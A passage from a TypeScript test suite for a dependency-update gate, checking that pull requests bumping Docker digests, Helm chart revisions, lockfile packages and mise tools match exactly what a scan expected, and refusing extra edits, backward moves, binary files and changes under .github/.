      );
    });

    it('passes the runtime image’s move with the Node it brings, the line’s one ticket, as app #79 should have been (test 10)', async () => {
      // The same bytes as Node's own move: the gate makes them from the runtime's move, whichever of the day's moves
      // the scan lists beside it.
      for (const scan of [[distroless], [node, distroless]]) {
        const asked: PinStepMove[][] = [];
        expect(await proveMove(changed, scan, read(asked))).toMatchObject({ rule: 'move' });
        expect(asked.flat()).toContainEqual({
          ecosystem: 'docker',
          name: runtime,
          from: 'nonroot',
          to: `nonroot@${D_NEW}`,
        });
      }
      // The runtime's line alone, its Node left behind, is what failed `image builds`: not the move.
      const alone = [modified('Dockerfile', dockerfile, dockerfile.replace(`nonroot@${D_OLD}`, `nonroot@${D_NEW}`))];
      expect(reasonOf(await proveMove(alone, [distroless], read([])))).toBe(
        `Dockerfile:1 is \`FROM node:24.22.0-alpine3.24@${D_OLD} AS build\` where the scan's moves make \`FROM node:24.22.3-alpine3.24@${D_NEW} AS build\``,
      );
    });
  });
});

describe('an image that brings another pin, made by the pin step on main (tests 6 and 12)', () => {
  it('passes Playwright’s image with its library, made by the step as the scan made it (test 6)', async () => {
    const browser = 'apps/factory/Dockerfile.browser';
    const playwright = 'mcr.microsoft.com/playwright';
    const files: Record<string, string> = {
      [browser]: `FROM node:24.22.2-trixie-slim@${D_OLD} AS node\nFROM ${playwright}:v1.65.0-noble@${D_OLD} AS browsers\n`,
      [LOCK]: "lockfileVersion: '9.0'\npackages:\n  playwright@1.65.0:\n    resolution: {integrity: sha512-a}\n",
      'apps/factory/package.json': '{ "dependencies": { "playwright": "^1.65.0" } }\n',
    };
    const moved: Record<string, string> = {
      [browser]: (files[browser] as string).replace(`v1.65.0-noble@${D_OLD}`, `v1.65.1-noble@${D_NEW}`),
      [LOCK]: (files[LOCK] as string).replace('1.65.0', '1.65.1'),
      'apps/factory/package.json': (files['apps/factory/package.json'] as string).replace('1.65.0', '1.65.1'),
    };
    const image = move({
      name: playwright,
      pins: [{ file: browser, line: 2 }],
      from: 'v1.65.0-noble',
      to: `image v1.65.1-noble@${D_NEW}`,
    });
    const asked: PinStepMove[][] = [];
    const read: MoveIO = {
      base: (path) => files[path],
      derive: async (moves) => {
        asked.push([...moves]);
        return new Map(Object.entries(moved));
      },
    };
    const whole = Object.entries(moved).map(([path, head]) => modified(path, files[path] as string, head));
    expect(await proveMove(whole, [image], read)).toMatchObject({ rule: 'move' });
    expect(asked).toEqual([
      [{ ecosystem: 'docker', name: playwright, from: 'v1.65.0-noble', to: `v1.65.1-noble@${D_NEW}` }],
    ]);
    // The image's FROM alone, as Dependabot's pull request moves it without its library: not the move.
    expect(reasonOf(await proveMove([whole[0] as Changed], [image], read))).toMatch(/^it leaves .* unmoved/);
  });

  it('passes the app’s Syft under deploy/ as an edit of its FROM, as one at the root is (test 12)', async () => {
    const syft = 'deploy/images/syft/Dockerfile';
    const base = `# Syft's one pin.\nFROM ghcr.io/anchore/syft:v1.54.0@${D_OLD}\n`;
    const scan = [
      move({
        repository: APP,
        lane: 'worker',
        name: 'ghcr.io/anchore/syft',
        pins: [{ file: syft, line: 2 }],
        from: 'v1.54.0',
        to: `image v1.57.2@${D_NEW}`,
      }),
    ];
    const asked: PinStepMove[][] = [];
    const read: MoveIO = { base: (path) => (path === syft ? base : undefined), derive: step(asked) };
    const head = base.replace(`v1.54.0@${D_OLD}`, `v1.57.2@${D_NEW}`);
    expect(await proveMove([modified(syft, base, head)], scan, read)).toMatchObject({ rule: 'move' });
    expect(asked).toEqual([]);
  });
});

describe('what is not a move, and says what differs', () => {
  it('refuses a move backward, or to another version than the scan’s (N3)', async () => {
    expect(
      reasonOf(await prove(change({ [PROMETHEUS]: swap(PROMETHEUS, '29.35.0', '29.30.0') }), ['prometheus'])),
    ).toBe(`${PROMETHEUS}:6 is \`targetRevision: 29.30.0\` where the scan's moves make \`targetRevision: 29.47.2\``);
    expect(
      reasonOf(await prove(change({ [PROMETHEUS]: swap(PROMETHEUS, '29.35.0', '29.48.0') }), ['prometheus'])),
    ).toContain('29.47.2');
  });

  it('refuses a digest the scan did not read from the registry, at the scan’s own tag too (N3)', async () => {
    const other = swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_OTHER}`);
    expect(reasonOf(await prove(change({ [POSTGRES]: other }), ['postgres']))).toContain(
      `where the scan's moves make \`image: postgres:18.7-alpine3.24@${D_NEW}\``,
    );
    const kept = swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.6-alpine3.24@${D_NEW}`);
    expect(reasonOf(await prove(change({ [POSTGRES]: kept }), ['postgres']))).toContain(`${POSTGRES}:3 is`);
  });

  it('refuses anything beyond its pins: another line, the pin’s line written otherwise, another file (N4)', async () => {
    const moved = swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_NEW}`);
    expect(
      reasonOf(await prove(change({ [POSTGRES]: moved.replace('name: postgres', 'name: postgres2') }), ['postgres'])),
    ).toBe(`${POSTGRES}:4 is \`name: postgres2\` where the scan's moves make \`name: postgres\``);
    const spaced = moved.replace('image: postgres', 'image:  postgres');
    expect(reasonOf(await prove(change({ [POSTGRES]: spaced }), ['postgres']))).toContain(`${POSTGRES}:3 is`);
    expect(reasonOf(await prove(change({ [POSTGRES]: `${moved}# and a line\n` }), ['postgres']))).toBe(
      `${POSTGRES}:5 is \`# and a line\` where the scan's moves make an empty line`,
    );
    // Another registry's copy of the image, at the scan's tag and digest.
    const copy = swap(
      POSTGRES,
      `postgres:18.6-alpine3.24@${D_OLD}`,
      `ghcr.io/someone/postgres:18.7-alpine3.24@${D_NEW}`,
    );
    expect(reasonOf(await prove(change({ [POSTGRES]: copy }), ['postgres']))).toContain(`${POSTGRES}:3 is`);
    const elsewhere = change({ [POSTGRES]: moved, 'apps/factory/src/main.ts': 'changed\n' });
    expect(reasonOf(await prove(elsewhere, ['postgres']))).toBe(
      'apps/factory/src/main.ts:1 changes, and no move it carries writes apps/factory/src/main.ts',
    );
  });

  it('refuses a move made in part: one Application of two left unmoved', async () => {
    expect(
      reasonOf(await prove(change({ [OTEL]: swap(OTEL, '0.174.0', '0.178.3') }), ['opentelemetry-collector'])),
    ).toBe(`it leaves ${POD_LOGS} unmoved, which the moves it carries write`);
  });

  it('refuses a file added, deleted, renamed or changed in mode, and anything under .github/ (N4)', async () => {
    const moved = { [POSTGRES]: swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_NEW}`) };
    const added = change(moved, [{ path: 'deploy/x.yaml', status: 'A', head: 'x' }]);
    expect(reasonOf(await prove(added, ['postgres']))).toContain('is added');
    const deleted = change(moved, [{ path: 'deploy/x.yaml', status: 'D', base: 'x' }]);
    expect(reasonOf(await prove(deleted, ['postgres']))).toContain('is deleted');
    const mode = change(moved).map((file) => ({ ...file, modes: ['100644', '100755'] as [string, string] }));
    expect(reasonOf(await prove(mode, ['postgres']))).toContain('changes its mode');
    const link = change(moved).map((file) => ({ ...file, modes: ['120000', '120000'] as [string, string] }));
    expect(reasonOf(await prove(link, ['postgres']))).toContain('not a regular file');
    const workflow = change(moved, [{ path: '.github/workflows/check.yml', base: 'a', head: 'b' }]);
    expect(reasonOf(await prove(workflow, ['postgres']))).toContain('no move is made under .github/');
  });

  it('refuses a file whose bytes are not UTF-8 on either side, whatever else it carries (S-M2)', async () => {
    const moved = { [POSTGRES]: swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_NEW}`) };
    for (const [base, head] of [
      [null, null],
      ['png', null],
      [null, 'png'],
    ] as const) {
      const binary = change(moved, [{ path: 'apps/console/public/icon.png', base, head }]);
      expect(reasonOf(await prove(binary, ['postgres']))).toBe(
        'apps/console/public/icon.png is not UTF-8 text, and a move writes text alone',
      );
    }
  });

  it('reads text from bytes strictly: different invalid bytes are no text, and a mark at the start is kept', () => {
    // Leniently, both read as `A\uFFFDB`, and would compare the same.
    expect(new TextDecoder().decode(Uint8Array.of(0x41, 0x80, 0x42))).toBe(
      new TextDecoder().decode(Uint8Array.of(0x41, 0xff, 0x42)),
    );
    expect(exactText(Uint8Array.of(0x41, 0x80, 0x42))).toBeNull();
    expect(exactText(Uint8Array.of(0x41, 0xff, 0x42))).toBeNull();
    expect(exactText(Uint8Array.of(0xef, 0xbb, 0xbf, 0x41))).toBe('\uFEFFA');
    expect(exactText(new TextEncoder().encode('image: postgres\n'))).toBe('image: postgres\n');
  });

  it('is no move at all where it changes nothing', async () => {
    expect(await prove([], ['postgres'])).toEqual({ none: 'it changes no file' });
  });

  it('refuses a name the scan’s run moves none of, saying which', async () => {
    const moved = change({ [POSTGRES]: swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_NEW}`) });
    expect(await prove(moved, ['postgres', 'redis', 'mark-zod'])).toEqual({
      reason: "its description names redis, mark-zod, which main's newest scan moves none of",
    });
    // A lockfile's move is named by its mark alone: its public name is every package's in that file.
    expect(namedMoves(APP_SCAN, [`a package in \`${LOCK}\``], () => true)).toEqual({
      reason: expect.stringContaining('names a package'),
    });
  });

  describe('a name that is two moves: diff direct at 9.0.0 and a parent’s copy at 8.0.4, one mark', () => {
    const direct = { ...packageMove('diff', '9.0.0', '9.0.1', 7), index: 101 };
    const parents = { ...packageMove('diff', '8.0.4', '8.0.5', 9), index: 102 };
    const BRANCH = pinBranchFor(TOOLCHAIN_FILES);
    const made = (moves: number[]) => [{ files: [...TOOLCHAIN_FILES], major: false, moves }];

    it('makes of them the ones its group carries: those the scan’s step made on its branch', async () => {
      const scan = [...APP_SCAN, direct, parents];
      expect(namedMoves(scan, ['mark-diff'], carriedOn(BRANCH, made([101])))).toEqual([direct]);
      expect(namedMoves(scan, ['mark-diff', 'mark-protobufjs'], carriedOn(BRANCH, made([102, 2])))).toEqual([
        APP_SCAN[1],
        parents,
      ]);
      expect(namedMoves(scan, ['mark-diff'], carriedOn(BRANCH, made([101, 102])))).toEqual([direct, parents]);
      // The pin step is asked for the one move the pull request carries, so it makes what the pull request has.
      const asked: PinStepMove[][] = [];
      const one = namedMoves(scan, ['mark-diff'], carriedOn(BRANCH, made([101])));
      if (!Array.isArray(one)) throw new Error(one.reason);
      await proveMove(change({ [LOCK]: lockfile('1.14.5', '7.6.5') }), one, io(step(asked)));
      expect(asked).toEqual([[{ ecosystem: 'npm', name: 'diff', from: '9.0.0', to: '9.0.1', fixed: [] }]]);
    });

    it('takes a major’s on its own branch alone, and refuses a name its group carries none of', () => {
      const major = { ...parents, to: 'version 9.0.1', withheld: { ...parents.withheld, to: 'version 9.0.1' } };
      const majorMove = { ...major, major: true } as ScanMove;
      const scan = [direct, majorMove];
      const groups = [...made([101]), { files: [...TOOLCHAIN_FILES], major: true, moves: [102] }];
      expect(namedMoves(scan, ['mark-diff'], carriedOn(BRANCH, groups))).toEqual([direct]);
      expect(namedMoves(scan, ['mark-diff'], carriedOn(pinBranchFor(TOOLCHAIN_FILES, true), groups))).toEqual([
        majorMove,
      ]);
      // Another branch, or one whose group the scan's step made without them, carries neither.
      for (const carries of [carriedOn(pinBranchFor(['Dockerfile']), groups), carriedOn(BRANCH, made([]))])
        expect(namedMoves(scan, ['mark-diff'], carries)).toEqual({
          reason:
            "its description names mark-diff, each more than one move of main's newest scan, and none of them its group's",
        });
    });
  });

  it('refuses a change that carries a move its description does not name, exact copy of the scan’s though it is', async () => {
    const both = change({
      [POSTGRES]: swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_NEW}`),
      [PROMETHEUS]: swap(PROMETHEUS, '29.35.0', '29.47.2'),
    });
    expect(await prove(both, ['postgres', 'prometheus'])).toMatchObject({ rule: 'move' });
    expect(reasonOf(await prove(both, ['postgres']))).toBe(
      `${PROMETHEUS}:6 changes, and no move it carries writes ${PROMETHEUS}`,
    );
  });

  it('refuses an image of ours, which passes only as an exact pin (N5)', async () => {
    const ours = 'deploy/base/factory/factory.yaml';
    const scan = [
      move({
        name: 'ghcr.io/the-roganator/cv-software-factory/factory',
        pins: [{ file: ours, line: 1 }],
        from: 'main',
        to: `image main@${D_NEW}`,
      }),
    ];
    const reference = 'image: ghcr.io/the-roganator/cv-software-factory/factory:main@';
    const changed = [modified(ours, `${reference}${D_OLD}`, `${reference}${D_NEW}`)];
    expect(reasonOf(await proveMove(changed, scan, io()))).toContain('passes only as an exact pin');
  });

  it('is no move where the pin’s line on main is no longer what the scan read', async () => {
    const shifted: Record<string, string> = { ...MAIN, [PROMETHEUS]: `# a new first line\n${MAIN[PROMETHEUS]}` };
    const head = (shifted[PROMETHEUS] as string).replace('29.35.0', '29.47.2');
    const changed = [modified(PROMETHEUS, shifted[PROMETHEUS] as string, head)];
    const named = SCAN.filter((m) => m.name === 'prometheus');
    expect(reasonOf(await proveMove(changed, named, { base: (path) => shifted[path], derive: step() }))).toBe(
      `the gate cannot make prometheus on main: ${PROMETHEUS}:6 is not prometheus's pin at 29.35.0 now: main moved since the scan`,
    );
  });
});

describe('a move the scan gave to no one to make', () => {
  const postgres = change({ [POSTGRES]: swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_NEW}`) });

  const laned = (lane: ScanMove['lane']) => SCAN.map((m) => (m.name === 'postgres' ? { ...m, lane } : m));

  it('refuses a move in the lane `issue` or `none`, and whatever else the pull request carries with it', async () => {
    for (const lane of ['issue', 'none'] as const) {
      const result = await prove(postgres, ['postgres'], laned(lane));
      expect(result).toEqual({
        reason: `postgres is in the scan's lane \`${lane}\`, which no one makes unattended: it waits for Martin`,
      });
    }
    const both = change({
      [POSTGRES]: swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_NEW}`),
      [PROMETHEUS]: swap(PROMETHEUS, '29.35.0', '29.47.2'),
    });
    expect(await prove(both, ['postgres', 'prometheus'], laned('issue'))).toMatchObject({
      reason: expect.stringContaining('waits for Martin'),
    });
  });

  it('makes the lanes the App makes: `worker` and `cluster`', async () => {
    for (const lane of ['worker', 'cluster'] as const)
      expect(await prove(postgres, ['postgres'], laned(lane))).toMatchObject({ rule: 'move' });
  });
});

describe('a move is written only on the pin the scan named', () => {
  const FILE = 'deploy/a.yaml';
  const D_BETA = digest('d');
  const MOVED = /main moved since the scan/;
  const one = (base: string, head: string, scan: ScanMove[], over: Partial<MoveIO> = {}, rewrites?: number[]) =>
    proveMove([{ ...modified(FILE, base, head), rewrites }], scan, {
      base: (path) => (path === FILE ? base : undefined),
      derive: step(),
      ...over,
    });

  it('refuses an image’s move where its line on main now holds another image at the same tag', async () => {
    // The scan read alpha on line 2, under a comment main has since lost: its line 2 is beta's now.
    const base = `image: docker.io/library/alpha:v1.2.3@${D_OLD}\nimage: docker.io/library/beta:v1.2.3@${D_BETA}\nreplicas: 1\n`;
    const head = base.replace(`beta:v1.2.3@${D_BETA}`, `beta:v1.2.4@${D_NEW}`);
    const alpha = move({
      name: 'docker.io/library/alpha',
      pins: [{ file: FILE, line: 2 }],
      from: 'v1.2.3',
      to: `image v1.2.4@${D_NEW}`,
    });
    const scanned = [{ image: `docker.io/library/alpha:v1.2.3@${D_OLD}`, pin: { file: FILE, line: 2 } }];
    for (const over of [{}, { scanned }]) {
      const said = reasonOf(await one(base, head, [alpha], over, [2]));
      expect(said).toBe(
        `the gate cannot make docker.io/library/alpha on main: ${FILE}:2 is not docker.io/library/alpha's pin at v1.2.3${'scanned' in over ? `@${D_OLD}` : ''} now: main moved since the scan`,
      );
    }
    // On its own line still, it is the move.
    const own = base.replace(`alpha:v1.2.3@${D_OLD}`, `alpha:v1.2.4@${D_NEW}`);
    expect(await one(base, own, [{ ...alpha, pins: [{ file: FILE, line: 1 }] }], {}, [1])).toMatchObject({
      rule: 'move',
    });
  });

  it('refuses it where the line pins the image at another digest than the scan read there', async () => {
    const base = `image: postgres:18.6-alpine3.24@${D_OTHER}\n`;
    const head = `image: postgres:18.7-alpine3.24@${D_NEW}\n`;
    const postgres = move({
      name: 'postgres',
      pins: [{ file: FILE, line: 1 }],
      from: '18.6-alpine3.24',
      to: `image 18.7-alpine3.24@${D_NEW}`,
    });
    const at = (image: string) => ({ scanned: [{ image, pin: { file: FILE, line: 1 } }] });
    expect(reasonOf(await one(base, head, [postgres], at(`postgres:18.6-alpine3.24@${D_OLD}`)))).toMatch(MOVED);
    expect(await one(base, head, [postgres], at(`postgres:18.6-alpine3.24@${D_OTHER}`))).toMatchObject({
      rule: 'move',
    });
    // Another image the scan read at that pin says nothing of this one's digest.
    expect(await one(base, head, [postgres], at(`redis:18.6-alpine3.24@${D_OLD}`))).toMatchObject({ rule: 'move' });
  });

  it('knows a chart’s image, whose value writes its tag alone, by the digest the scan read there', async () => {
    // Kyverno's values: every image at one tag, each known by its digest alone.
    const values = `a:\n  tag: v1.19.1@${D_OLD}\nb:\n  tag: v1.19.1@${D_BETA}\n`;
    const kyverno = (line: number) =>
      move({
        name: 'kyverno: reg.kyverno.io/kyverno/kyverno',
        pins: [{ file: FILE, line }],
        from: 'v1.19.1',
        to: `image v1.20.0@${D_NEW}`,
      });
    const scanned = (line: number) => ({
      scanned: [{ image: `reg.kyverno.io/kyverno/kyverno:v1.19.1@${D_OLD}`, pin: { file: FILE, line } }],
    });
    const first = values.replace(`v1.19.1@${D_OLD}`, `v1.20.0@${D_NEW}`);
    expect(await one(values, first, [kyverno(2)], scanned(2))).toMatchObject({ rule: 'move' });
    // The scan read it on line 4, which main has since given the other image: not written there.
    const second = values.replace(`v1.19.1@${D_BETA}`, `v1.20.0@${D_NEW}`);
    expect(reasonOf(await one(values, second, [kyverno(4)], scanned(4)))).toMatch(MOVED);
    // With no digest of the scan's to know it by, a tag alone is no one's pin.
    expect(reasonOf(await one(values, first, [kyverno(2)]))).toMatch(MOVED);
  });

  it('refuses a chart’s move where its line is another chart’s `targetRevision`, at the same version', async () => {
    const two = `${application('loki', '1.2.3')}---\n${application('tempo', '1.2.3')}`;
    const lines = two.split('\n');
    const [loki, tempo] = [lines.indexOf('      chart: loki') + 2, lines.indexOf('      chart: tempo') + 2];
    const chart = (line: number) =>
      move({ name: 'loki', pins: [{ file: FILE, line }], from: '1.2.3', to: 'chart loki 1.2.4' });
    const at = (line: number) => lines.map((each, i) => (i === line - 1 ? each.replace('1.2.3', '1.2.4') : each));
    expect(await one(two, at(loki).join('\n'), [chart(loki)])).toMatchObject({ rule: 'move' });
    expect(reasonOf(await one(two, at(tempo).join('\n'), [chart(tempo)]))).toBe(
      `the gate cannot make loki on main: ${FILE}:${tempo} is not loki's pin at 1.2.3 now: main moved since the scan`,
    );
    expect(chartPinAt(lines, loki, 'loki', '1.2.3')).toBe(true);
    expect(chartPinAt(lines, loki, 'loki', '1.2.4')).toBe(false);
    expect(chartPinAt(lines, tempo, 'loki', '1.2.3')).toBe(false);
    // One Application with two charts at one version: each chart's pin is the revision nearest its own `chart:`.
    const sources = [
      '    - chart: loki',
      '      targetRevision: 1.2.3',
      '    - chart: tempo',
      '      targetRevision: 1.2.3',
    ];
    expect(chartPinAt(sources, 2, 'loki', '1.2.3')).toBe(true);
    expect(chartPinAt(sources, 4, 'loki', '1.2.3')).toBe(false);
    // The Makefile installs one chart, at the version its variable holds.
    expect(chartPinAt(['ARGOCD_CHART := 10.20.0'], 1, 'argo-cd', '10.20.0')).toBe(true);
  });

  it('refuses two moves that name one line: neither is the one move of that pin', async () => {
    const base = `image: docker.io/library/alpha:v1.2.3@${D_OLD}\n`;
    const head = `image: docker.io/library/alpha:v1.2.4@${D_NEW}\n`;
    const alpha = move({
      name: 'docker.io/library/alpha',
      pins: [{ file: FILE, line: 1 }],
      from: 'v1.2.3',
      to: `image v1.2.4@${D_NEW}`,
    });
    expect(await one(base, head, [alpha])).toMatchObject({ rule: 'move' });
    for (const other of [{ ...alpha, name: 'docker.io/library/beta' }, { ...alpha }])
      expect(reasonOf(await one(base, head, [alpha, other]))).toBe(
        `docker.io/library/alpha and ${other.name} both name ${FILE}:1, and neither is the one move of that pin`,
      );
  });

  it('refuses a tool’s move where its line in mise.lock is another entry’s, or another version', async () => {
    const lock = '[[tools.k3d]]\nversion = "5.8.3"\n\n[[tools.kubectl]]\nversion = "5.8.3"\n';
    const made = lock.replace('"5.8.3"', '"5.9.0"');
    const proxy = (line: number) =>
      move({
        name: 'ghcr.io/k3d-io/k3d-proxy',
        pins: [{ file: 'mise.lock', line }],
        from: '5.8.3',
        to: `image 5.9.0@${D_NEW}`,
      });
    const tool = (name: string, line: number) =>
      move({ name, pins: [{ file: 'mise.lock', line }], from: '5.8.3', to: `tool ${name} 5.9.0` });
    const prove = (scan: ScanMove[], base = lock, head = made, rewrites = [2]) =>
      proveMove([{ ...modified('mise.lock', base, head), rewrites }], scan, {
        base: (path) => (path === 'mise.lock' ? base : undefined),
        derive: async () => new Map([['mise.lock', made]]),
      });
    expect(await prove([proxy(2)])).toMatchObject({ rule: 'move' });
    expect(await prove([tool('k3d', 2)])).toMatchObject({ rule: 'move' });
    // Line 5 is kubectl's version now: the step would move kubectl as if it were k3d.
    const stray = lock.replace(/"5\.8\.3"\n$/, '"5.9.0"\n');
    for (const scan of [[proxy(5)], [tool('k3d', 5)]])
      expect(reasonOf(await prove(scan, lock, stray, [5]))).toBe(
        `the gate cannot make ${scan[0]?.name}: mise.lock:5 is not ${scan[0]?.name}'s pin at 5.8.3 now: main moved since the scan`,
      );
    // The entry's own, at a version the scan did not read.
    const later = lock.replace('"5.8.3"', '"5.8.4"');
    expect(reasonOf(await prove([tool('k3d', 2)], later, made))).toMatch(MOVED);
  });
});

describe('git’s lists', () => {
  it('reads each raw entry’s modes, status and path, a tab in the path kept', () => {
    const raw = `:100644 100755 ${'a'.repeat(40)} ${'b'.repeat(40)} M\tdeploy/a\tb.yaml\n:000000 100644 ${'0'.repeat(40)} ${'c'.repeat(40)} A\tnew.yaml\n`;
    expect(rawEntries(raw)).toEqual([
      { path: 'deploy/a\tb.yaml', status: 'M', modes: ['100644', '100755'] },
      { path: 'new.yaml', status: 'A', modes: ['000000', '100644'] },
    ]);
  });

  it('reads the lines of main’s text each hunk rewrites or removes, and the line an insertion follows', () => {
    expect(hunkLines('@@ -3 +3 @@\n-a\n+b\n@@ -10,2 +10,0 @@\n@@ -20,0 +19,4 @@\n@@ -0,0 +1 @@\n')).toEqual([
      3, 10, 11, 20, 1,
    ]);
  });
});
